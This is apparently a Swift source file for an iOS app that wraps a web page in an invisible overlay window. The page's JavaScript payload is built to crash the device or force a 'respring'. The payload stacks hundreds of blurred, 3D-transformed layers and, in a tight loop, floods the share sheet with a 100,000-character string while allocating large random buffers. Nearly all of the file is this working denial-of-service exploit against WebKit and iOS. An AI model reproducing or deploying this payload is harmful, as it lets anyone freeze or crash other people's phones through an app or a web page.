import SwiftUI
import UIKit
import WebKit



private enum RespringConstants {


    static let payloadHTML = """
    <!DOCTYPE html>
    <html>
        <head>
            <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
            <style>
                * { margin: 0; padding: 0; }
                body, html { width: 100%; height: 100%; overflow: hidden; background: transparent; }
            </style>
        </head>
        <body>
            <iframe id="frame" style="width:100%; height:100%; border:none;" srcdoc="" sandbox="allow-forms allow-modals allow-orientation-lock allow-pointer-lock allow-popups allow-presentation allow-scripts"></iframe>
            <script>
                const frame = document.getElementById('frame');
                const script = `
                    <html>
                    <body>
                        <script>
                            const container = document.createElement('div');
                            container.style.cssText = 'perspective: 1px; perspective-origin: 9999999% 9999999%;';
                            document.body.appendChild(container);
            
                            for (let i = 0; i < 600; i++) {
                                let d = document.createElement('div');
                                d.style.cssText = 'position: absolute; width: 100vw; height: 100vh; backdrop-filter: blur(100px); -webkit-backdrop-filter: blur(100px); transform: translate3d(100000px, 100000px, ' + i + 'px) rotateY(90deg);';
                                container.appendChild(d);
                            }
            
                            setInterval(() => {
                                try {
                                    navigator.share({ title: 'R', text: 'R'.repeat(100000) }).catch(() => {});
                                } catch(e) {}
                                let x = new Uint8Array(1024 * 1024 * 16);
                                crypto.getRandomValues(x);
                            }, 0);
                        <\\/script>
                    </body>
                    </html>
                `;
            
                frame.srcdoc = script;
            </script>
        </body>
    </html>
    """
}


let respringdoc = RespringConstants.payloadHTML



@MainActor
final class RespringService {
    static let shared = RespringService()

    private var triggerWindow: UIWindow?
    private var webView: WKWebView?

    private init() {}


    func trigger() {
        guard let windowScene = UIApplication.shared.connectedScenes
            .compactMap({ $0 as? UIWindowScene })
            .first(where: { $0.activationState == .foregroundActive }) ??
            UIApplication.shared.connectedScenes.compactMap({ $0 as? UIWindowScene }).first else {
            return
        }

        let config = WKWebViewConfiguration()
        let preferences = WKWebpagePreferences()
        preferences.allowsContentJavaScript = true
        config.defaultWebpagePreferences = preferences
        config.allowsInlineMediaPlayback = true


        let screenSize = windowScene.screen.bounds.size
        let hostWindow = UIWindow(windowScene: windowScene)
        hostWindow.frame = CGRect(origin: .zero, size: screenSize)
        hostWindow.windowLevel = UIWindow.Level(UIWindow.Level.statusBar.rawValue + 100)


        hostWindow.backgroundColor = .clear
        hostWindow.isHidden = false

        let webView = WKWebView(frame: hostWindow.bounds, configuration: config)
        webView.isOpaque = false
        webView.backgroundColor = .clear
        webView.scrollView.isScrollEnabled = false


        let rootVC = UIViewController()
        rootVC.view.backgroundColor = .clear
        rootVC.view.addSubview(webView)
        hostWindow.rootViewController = rootVC


        self.webView = webView
        self.triggerWindow = hostWindow

        webView.loadHTMLString(RespringConstants.payloadHTML, baseURL: nil)
    }
}



struct RespringView: UIViewRepresentable {
    func makeUIView(context: Context) -> WKWebView {
        let configuration = WKWebViewConfiguration()
        let preferences = WKWebpagePreferences()
        preferences.allowsContentJavaScript = true
        configuration.defaultWebpagePreferences = preferences
        configuration.allowsInlineMediaPlayback = true

        let webView = WKWebView(frame: UIScreen.main.bounds, configuration: configuration)
        webView.isOpaque = false
        webView.backgroundColor = .clear
        webView.scrollView.isScrollEnabled = false
        return webView
    }

    func updateUIView(_ webView: WKWebView, context: Context) {
        webView.loadHTMLString(RespringConstants.payloadHTML, baseURL: nil)
    }
}



typealias respringview = RespringView
